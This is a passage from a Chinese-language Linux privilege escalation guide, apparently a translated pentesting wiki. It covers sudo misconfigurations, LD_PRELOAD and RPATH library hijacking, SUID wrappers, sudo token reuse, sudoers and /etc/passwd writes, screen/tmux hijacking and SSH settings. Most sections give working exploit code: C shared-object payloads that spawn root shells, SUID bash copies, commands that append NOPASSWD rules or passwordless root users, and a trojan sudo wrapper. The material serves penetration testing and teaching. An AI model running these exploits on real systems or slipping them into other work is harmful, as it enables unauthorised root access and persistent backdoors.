cat /home/$USER/docker/previous/public/examples/flag
```

Terraform 会解析符号链接，并将实际的 `/root/root.txt` 复制到攻击者可读取的目标位置。同样的方法也可用于向特权路径中**写入**内容：预先创建目标符号链接（例如，将提供程序的目标路径指向 `/etc/cron.d/` 内部）。

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>要求 TTY / !要求 TTY

在某些较旧的发行版上，sudo 可以配置为启用 `requiretty`，强制 sudo 只能从交互式 TTY 运行。如果设置了 `!requiretty`（或未设置该选项），则可以从反向 shell、cron 作业或脚本等非交互式上下文中执行 sudo。

```bash
Defaults !requiretty
```

这本身并不是直接漏洞，但它扩大了无需完整 PTY 即可滥用 sudo 规则的情形。

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / 不安全的 secure_path → PATH 劫持

如果 `sudo -l` 显示 `env_keep+=PATH`，或者 `secure_path` 中包含攻击者可写的条目（例如 `/home/<user>/bin`）， sudo 允许执行的目标中，未使用完整路径的外部命令可能会被同名命令替代。<sup>[[3]](#references)</sup> 如果实际生效的 `secure_path` 未设置，**且**命令的 sudo 环境保留了由调用者控制的 `PATH`，也值得进一步检查；未设置本身并不能证明这一点。只读取获准的脚本，不要运行它；然后确认确切的 RunAs 和参数规则、实际生效的命令搜索路径，以及一个更早被搜索且可写、可遍历并包含该命令名称的目录。身份验证、`NOEXEC`、shell 内建命令以及绝对命令路径都可能改变结果。

- 要求：一条 sudo 规则（通常为 `NOPASSWD`），用于运行会通过非绝对路径调用命令（`free`、`df`、`ps` 等）的脚本或二进制文件；并且有一个排在搜索首位的可写 PATH 条目。

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>通过 Sudo 执行绕过路径限制
**跳转**以读取其他文件或使用**符号链接**。例如，sudoers 文件中：_hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

如果使用了**通配符**（\*），就更容易了：

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**应对措施**：[https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>不带命令路径的 Sudo 命令/SUID 二进制文件

如果将 **sudo 权限**授予单个命令，且**未指定路径**：_hacker10 ALL= (root) less_，则可以通过更改 PATH 变量来利用这一点

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

如果 **suid** 二进制文件**执行另一个命令时未指定其路径（务必使用** _**strings**_ **检查可疑 SUID 二进制文件的内容）**，也可以使用这种技术。

[执行载荷的示例。](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>指定命令路径的 SUID 二进制文件

如果 **suid** 二进制文件**执行另一个命令时指定了路径**，那么可以尝试**导出一个函数**，并将其命名为 suid 文件所调用的命令。

例如，如果 suid 二进制文件调用 _**/usr/sbin/service apache2 start**_，则需要尝试创建并导出该函数：

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

然后，调用 suid 二进制文件时，就会执行此函数

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>自定义 SUID 复制包装器

由 root 所有、接受源路径和目标路径的 SUID 实用程序可能跨越两种不同的信任边界。如果它根据任一参数拼接 shell 命令（例如，将构造出的 `cp` 命令传递给 `system()`），shell 元字符就可能以该程序的有效权限执行其他命令。即使它不通过 shell 安全地调用 `cp`，不受限制的目标路径也可能允许以特权任意写入诸如 `/etc/passwd` 这样的文件。检查包装器的参数处理方式、有效 UID 行为、目标路径限制，以及复制的文件是否保留调用者控制的内容；仅凭通用的 `cp` 错误或 SUID 位，无法证明存在上述任一问题。在进行任何手动测试之前，先以被动方式枚举该二进制文件及其权限。

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>由 SUID 包装器执行的可写脚本

一种常见的自定义应用配置错误是：由 root 所有的 SUID 二进制包装器会执行一个脚本，而低权限用户可以写入该脚本。

典型模式：

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

如果 `/usr/local/bin/backup.sh` 可写，就可以追加载荷命令，然后执行 SUID 包装器：

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

快速检查：

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

这种攻击途径在 `/usr/local/bin` 中提供的“维护”/“备份”包装器里尤为常见。

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD 与 **LD_LIBRARY_PATH**

**LD_PRELOAD** 环境变量用于指定一个或多个共享库（.so 文件），由加载器在其他所有库之前加载，其中包括标准 C 库（`libc.so`）。此过程称为预加载库。

不过，为了维护系统安全并防止此功能遭到利用，尤其是针对 **suid/sgid** 可执行文件，系统会强制实施以下条件：

- 对于真实用户 ID（_ruid_）与有效用户 ID（_euid_）不匹配的可执行文件，加载器会忽略 **LD_PRELOAD**。
- 对于带有 suid/sgid 的可执行文件，只有位于标准路径且本身也带有 suid/sgid 的库才会被预加载。

如果你能够使用 `sudo` 执行命令，并且 `sudo -l` 的输出包含 **env_keep+=LD_PRELOAD** 语句，就可能发生权限提升。此配置允许 **LD_PRELOAD** 环境变量保留并被识别，即使命令是通过 `sudo` 运行的也不例外，这可能导致以提升后的权限执行任意代码。<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

另存为 **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

然后使用以下命令**编译它**：

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

最后，运行以下命令**提升权限**

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> 如果攻击者控制了 **LD_LIBRARY_PATH** 环境变量，也可以利用类似的权限提升漏洞，因为攻击者可以控制搜索库文件的路径。

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID 二进制文件——.so 注入

遇到具有 **SUID** 权限且看起来不寻常的二进制文件时，最好检查它是否正确加载 **.so** 文件。可以运行以下命令进行检查：<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

例如，如果遇到类似 _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (没有那个文件或目录)"_ 的错误，就表明可能存在可利用之处。

要利用这一点，可以创建一个 C 文件，例如 _"/path/to/.config/libcalc.c"_，并在其中写入以下代码：

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

编译并执行此代码后，它会尝试通过操纵文件权限并以提升后的权限执行 shell 来提升权限。

使用以下命令将上述 C 文件编译为共享对象（.so）文件：

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

最后，运行受影响的 SUID 二进制文件应会触发漏洞利用，从而可能导致系统遭到入侵。

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>共享对象劫持

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

现在，我们已经找到一个会从可写目录加载库的 SUID 二进制文件，接下来在该目录中创建具有所需名称的库：

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

如果出现类似以下错误

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

这意味着你生成的库需要包含一个名为 `a_function_name` 的函数。

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) 是一个精选的 Unix 二进制文件列表，攻击者可以利用其中的程序绕过本地安全限制。[**GTFOArgs**](https://gtfoargs.github.io/) 作用相同，但适用于你**只能注入参数**的情况。

该项目收录了 Unix 二进制文件的合法功能，这些功能可被滥用来逃逸受限 shell、提升或维持高权限、传输文件、启动绑定 shell 和反向 shell，以及协助完成其他后渗透任务。

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

如果你可以访问 `sudo -l`，可以使用工具 [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) 检查它能否找到利用任何 sudo 规则的方法。

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>重用 Sudo 令牌

如果你拥有 **sudo 访问权限**但没有密码，可以通过**等待 sudo 命令执行，然后劫持会话令牌**来提升权限。<sup>[[18]](#references)</sup>

提权要求：

- 你已经以用户“_sampleuser_”的身份获得了一个 shell
- “_sampleuser_”在**过去 15 分钟内** **使用过 `sudo`** 执行命令（默认情况下，sudo 令牌的有效期为此时长；有了该令牌，我们便能使用 `sudo` 而无需输入密码）
- `cat /proc/sys/kernel/yama/ptrace_scope` 的结果为 0
- `gdb` 可用（你能够上传它）

（你可以通过 `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` 临时启用 `ptrace_scope`，也可以修改 `/etc/sysctl.d/10-ptrace.conf` 并将 `kernel.yama.ptrace_scope = 0` 设为永久配置）

如果满足所有这些要求，**你可以通过以下方式提权：** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- `exploit.sh` 这个**第一个漏洞利用脚本**会在 _/tmp_ 中创建二进制文件 `activate_sudo_token`。你可以用它在当前会话中**激活 sudo 令牌**（它不会自动为你打开 root shell，请执行 `sudo su`）：

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- `exploit_v2.sh` 这个**第二个漏洞利用脚本**会在 _/tmp_ 中创建一个 sh shell，**其所有者为 root 且设置了 setuid 位**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- `exploit_v3.sh` 这个**第三个漏洞利用脚本**会**创建一个 sudoers 文件**，使**sudo 令牌永久有效，并允许所有用户使用 sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<用户名>

如果你对该文件夹或其中创建的任何文件具有**写入权限**，就可以使用二进制文件 [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools)为用户和 PID**创建 sudo 令牌**。\
例如，如果你可以覆盖文件 _/var/run/sudo/ts/sampleuser_，并且有一个以该用户身份运行、PID 为 1234 的 shell，就可以通过执行以下操作**获得 sudo 权限**，而无需知道密码：

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### <span class="translation-source-anchor" id="etcsudoers-etcsudoersd"></span>/etc/sudoers、/etc/sudoers.d

文件 `/etc/sudoers` 和 `/etc/sudoers.d` 目录中的文件用于配置哪些人可以使用 `sudo`，以及如何使用。这些文件**默认情况下仅 root 用户和 root 组可读**。\
**如果**你可以**读取**此文件，就可能**获取一些有用的信息**；如果你可以**写入**任何文件，就能够**提升权限**。

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

如果你有写入权限，就可以滥用此权限

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

滥用这些权限的另一种方式：

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

除了 `sudo`，还有一些替代工具，例如 OpenBSD 的 `doas`；记得检查其配置文件 `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

如果 `doas` 允许使用编辑器或解释器，请检查 GTFOBins 风格的逃逸方法：

```bash
doas vim
:!/bin/sh
```

如果针对原版 Python 实现的 `dstat` 配置了可通过 `doas` 以 root 身份运行的规则，也值得检查其插件路径。其[手册](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1)和[源代码](https://github.com/dstat-real/dstat/blob/master/dstat)将`/usr/share/dstat/`和`/usr/local/share/dstat/`列为`dstat_*.py`插件的存放位置。如果当前用户能够写入并搜索已安装版本实际使用的位置，那么选定的插件可能会以`doas`的 RunAs 身份运行。请确认有效规则、该版本中的插件查找方式、目录及其父目录的权限或 ACL，以及调用者是否能选择插件；仅发现`dstat`规则或可写目录，只能作为调查线索。其他`dstat`实现可能使用不同的插件系统。以被动方式检查元数据，不要加载插件。

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo 劫持

如果你知道某个**用户通常会连接到一台机器并使用`sudo`** 来提升权限，而你已在该用户的上下文中取得 shell，就可以**创建一个新的 sudo 可执行文件**，让它以 root 身份执行你的代码，然后再执行该用户的命令。接着，**修改该用户上下文中的 $PATH**（例如在 .bash_profile 中添加新路径），这样用户执行 sudo 时，就会运行你创建的 sudo 可执行文件。

请注意，如果用户使用的是其他 shell（而不是 bash），你就需要修改其他文件来添加新路径。例如，[sudo-piggyback](https://github.com/APTy/sudo-piggyback)会修改`~/.bashrc`、`~/.zshrc`和`~/.bash_profile`。另一个示例见[bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

或者运行类似以下的命令：

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>共享库

### ld.so

文件`/etc/ld.so.conf`指出**加载的配置文件位于何处**。通常，该文件包含以下路径：`include /etc/ld.so.conf.d/*.conf`

这意味着系统会读取`/etc/ld.so.conf.d/*.conf`中的配置文件。这些配置文件**指向其他目录**，系统会在其中**搜索** **库**。例如，`/etc/ld.so.conf.d/libc.conf`的内容是`/usr/local/lib`。**这意味着系统会在`/usr/local/lib`中搜索库**。

如果出于某种原因，**用户对**以下任一路径具有写入权限：`/etc/ld.so.conf`、`/etc/ld.so.conf.d/`、`/etc/ld.so.conf.d/`中的任意文件，或`/etc/ld.so.conf.d/*.conf`配置文件所指向的任意目录，那么该用户可能能够提升权限。\
请在以下页面查看**如何利用此项错误配置**：


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

将该库复制到`/var/tmp/flag15/`后，程序就会按`RPATH`变量的指定，在此位置使用它。

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

然后在`/var/tmp`中创建一个恶意库，使用`gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Capabilities（能力）

Linux 能力机制可为进程提供**一部分可用的 root 权限**。这实际上将 root **权限拆分为更小且各自独立的单元**。随后可以将这些单元分别授予进程。这样便能缩减权限的完整集合，降低遭受利用的风险。\
阅读以下页面，**进一步了解 capabilities 及其滥用方式**：


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>目录权限

对于目录，**“执行”位**表示受影响的用户可以使用“**cd**”进入该文件夹。\
**“读取”** 位表示用户可以**列出** **文件**，而 **“写入”** 位则表示 用户可以**删除**并**创建**新的**文件**。

## <span class="translation-source-anchor" id="acls"></span>ACL

访问控制列表（ACL）是自主权限控制的第二层，可**覆盖传统的 ugo/rwx 权限**。这些权限通过允许或拒绝特定用户（非所有者或组成员）访问文件或目录，增强了访问控制能力。这种级别的**细粒度控制可实现更精确的访问管理**。更多详情请见[**此处**](https://linuxconfig.org/how-to-manage-acls-on-linux)。<sup>[[19]](#references)</sup>

为用户“kali”**授予**对某个文件的读写权限：

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

从系统中**获取**具有特定 ACL 的文件：

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoers drop-in 文件中的隐藏 ACL 后门

一种常见的错误配置是：`/etc/sudoers.d/` 中由 root 所有、权限模式为 `440` 的文件，仍通过 ACL 向低权限用户授予写入权限。

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

如果看到类似 `user:alice:rw-` 的内容，用户便能追加 sudo 规则，尽管权限模式位有限制：

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

这是一条影响严重的 ACL 持久化/权限提升途径，因为仅通过 `ls -l` 进行检查时很容易忽略它。

## <span class="translation-source-anchor" id="open-shell-sessions"></span>打开的 Shell 会话

跨用户访问 GNU Screen 取决于**正在运行的会话配置和 ACL**，而不仅仅是版本。[GNU Screen 文档](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html)说明，该程序必须在构建时启用多用户支持；启用 `multiuser on`，并通过 `acladd` 或适当的 `aclchg` 授予权限后，其他用户便可连接。[手册还要求设置 setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html)，以便查找跨用户会话。仅凭一个可见的、由 root 所有的套接字或一个 SUID `screen` 二进制文件，并不能证明存在可连接的 root Shell。在将其视为权限提升途径之前，请确认当前活动会话已启用多用户模式、当前用户具有有效的输入/命令权限，并且该会话中的 Shell 以特权所有者身份运行。

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>screen 会话劫持

**列出 screen 会话**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![screen 会话劫持 - 套接字位置（某些系统会将其中一个显示为另一个的符号链接）：ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**连接到会话**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux 会话劫持

这是 **旧版 tmux 中的问题**。我无法以非特权用户身份劫持由 root 创建的 tmux（v2.1）会话。

**列出 tmux 会话**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![套接字位置（某些系统会将其中一个显示为另一个的符号链接）- tmux 会话劫持：tmux -S /tmp/dev sess ls 使用该套接字列出会话；你可以在该套接字中启动 tmux 会话……](<../../images/image (837).png>)

**连接到会话**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

查看 **HTB 的 Valentine 靶机**，了解示例。

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL 可预测 PRNG - CVE-2008-0166

在历史漏洞期间，使用受影响的 Debian 或其衍生版本的 OpenSSL 构建版本生成的密钥，其随机性可能可预测；主机当前使用的发行版或已修补的 OpenSSL 版本，无法证明旧密钥是如何生成的。使用合适的历史黑名单检查**具体密钥**及其来源。Debian 的 [`ssh-vulnkey` 手册](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html)介绍了如何检查公钥和 `authorized_keys`；[DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1)记录了 OpenSSL 修复情况。特权账户的 `authorized_keys` 中有一条记录，只有在对应的私钥可被找回，且当前生效的 SSH 策略仍允许该账户使用此密钥时，才可作为权限提升的线索；弱**主机**密钥本身并不是登录凭据。替换已泄露的密钥，并删除其旧授权。

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH 中值得关注的配置值

- **PasswordAuthentication：** 指定是否允许使用密码进行身份验证。上游 OpenSSH 的默认值为 `yes`；发行版的配置可能会覆盖此设置。
- **PubkeyAuthentication：** 指定是否允许使用公钥进行身份验证。默认值为 `yes`。
- **PermitEmptyPasswords**：在允许使用密码进行身份验证时，指定服务器是否允许使用空密码字符串的账户登录。默认值为 `no`。

### <span class="translation-source-anchor" id="login-control-files"></span>登录控制文件

这些文件会影响谁可以登录以及如何登录：

- **`/etc/nologin`**：如果该文件存在，则会阻止 root 以外的用户登录，并显示其中的消息。
- **`/etc/securetty`**：限制 root 的登录位置（TTY 允许列表）。
- **`/etc/motd`**：登录后的横幅信息（可能泄露环境或维护详情）。

### <span class="translation-source-anchor" id="permitrootlogin"></span>允许 root 用户登录

指定 root 是否可以通过 SSH 登录。上游 OpenSSH 的默认值为 `prohibit-password`；发行版配置可能会覆盖该值。可能的取值：

- `yes`：root 可以使用密码和私钥登录
- `without-password` 或 `prohibit-password`：root 只能使用私钥登录
- `forced-commands-only`：root 只能使用私钥登录，且必须指定 commands 选项
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>受信任的 SSH 用户证书颁发机构

`TrustedUserCAKeys` 指定 sshd 信任其用于签署**用户**证书的公钥。如果权限较低的用户能够读取对应的 CA 私钥，请检查谁可以获取证书，以及该证书可以用于认证哪些账户主体。`AuthorizedPrincipalsFile` 或 `AuthorizedPrincipalsCommand` 可限制接受的名称；如果两者均未配置，证书必须包含目标账户名。`PermitRootLogin prohibit-password` 会阻止通过密码认证 root，但仍可能允许通过证书认证。仅发现密钥路径暴露并不能证明可以访问：请确认公钥/私钥对、实际生效的 `Match` 规则、账户策略、密钥口令、吊销状态以及接受的签名算法。不要在枚举输出中包含私钥字节。请参阅[OpenSSH 服务器配置手册](https://man.openbsd.org/sshd_config#TrustedUserCAKeys)。

如果权限委派规则允许当前用户以密钥所有者的身份调用不受限制的[证书签名工具，例如 `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s)，即使该用户**无法读取**私钥 CA，仍可能使用它。请结合核查获准执行的确切命令及其参数、签名账户对密钥的访问权限、实际生效的 sshd 配置所信任的公用 CA、目标账户接受的主体、证书有效期以及该账户的登录策略。委派的签名命令或受信任的 CA 文件本身并不能证明可以访问其他账户；被动枚举期间不要签署测试证书。

有关单独的账户级 CA 信任路径，请参阅[SSH 证书主体分隔符混淆](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion)。

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>授权密钥文件

指定包含可用于用户认证的公钥的文件。它可以包含 `%h` 等标记，这些标记会被替换为主目录。**可以指定绝对路径**（以 `/` 开头），也可以指定**相对于用户主目录的路径**。例如：

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

该配置表示，如果你尝试使用用户“**testusername**”的**私钥**登录，SSH 会将你的密钥对应的公钥与 `/home/testusername/.ssh/authorized_keys` 和 `/home/testusername/access` 中的公钥进行比对

### ForwardAgent/AllowAgentForwarding

SSH 代理转发让你可以**使用本地 SSH 密钥，而不必将密钥留在**服务器上（无需口令!）。这样，你就可以通过 SSH **跳转** **到一台主机**，再从那里**跳转到另一台**主机 **使用**位于你的**初始主机**上的**密钥**。

你需要在 `$HOME/.ssh.config` 中设置此选项，如下所示：

```
Host example.com
  ForwardAgent yes
```

请注意，如果每次用户跳转到另一台机器时，`Host` 都是 `*`，那么该主机就能够访问密钥（这是一个安全问题）。

`/etc/ssh_config` 文件可以**覆盖**此**选项**，并允许或拒绝此配置。\
`/etc/sshd_config` 文件可以通过关键字 `AllowAgentForwarding` **允许**或**拒绝** ssh-agent 转发（默认允许）。

如果发现某个环境中配置了 Agent 转发，请阅读以下页面，因为**你可能可以滥用它来提升权限**：


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>有趣的文件

### <span class="translation-source-anchor" id="profiles-files"></span>配置文件

`/etc/profile` 文件和 `/etc/profile.d/` 下的文件都是**用户启动新 shell 时执行的脚本**。因此，如果你能够**写入或修改其中任何一个文件，就可以提升权限**。

```bash
ls -l /etc/profile /etc/profile.d/
```

如果发现任何奇怪的配置脚本，应检查其中是否包含**敏感信息**。

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadow 文件

根据操作系统的不同，`/etc/passwd` 和 `/etc/shadow` 文件可能使用不同的名称，也可能存在备份。因此，建议**找出所有这类文件**并**检查是否可以读取**它们，查看文件中**是否包含哈希值**：

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

有时，你可以在 `/etc/passwd`（或同等文件）中找到**密码哈希**

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>可写的 /etc/passwd

首先，使用以下命令之一生成密码。

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

然后添加用户 `hacker`，并添加生成的密码。

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

例如：`hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

现在可以使用 `su` 命令和 `hacker:hacker`

或者，你可以使用以下几行添加一个没有密码的虚拟用户。\
警告：这可能会降低当前机器的安全性。

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

注意：在 BSD 平台上，`/etc/passwd` 位于 `/etc/pwd.db` 和 `/etc/master.passwd`，而 `/etc/shadow` 则重命名为 `/etc/spwd.db`。

你应该检查是否可以**写入某些敏感文件**。例如，你能否写入某个**服务配置文件**？

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

例如，如果机器运行着 **tomcat** 服务器，而你可以**修改 /etc/systemd/ 中的 Tomcat 服务配置文件，** 那么就可以修改以下几行：

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

下次启动 tomcat 时，你的后门就会执行。

### <span class="translation-source-anchor" id="check-folders"></span>检查目录

以下目录可能包含备份或有用信息：**/tmp**、**/var/tmp**、**/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root**（你可能无法读取最后一个目录，但还是试试）

```bash
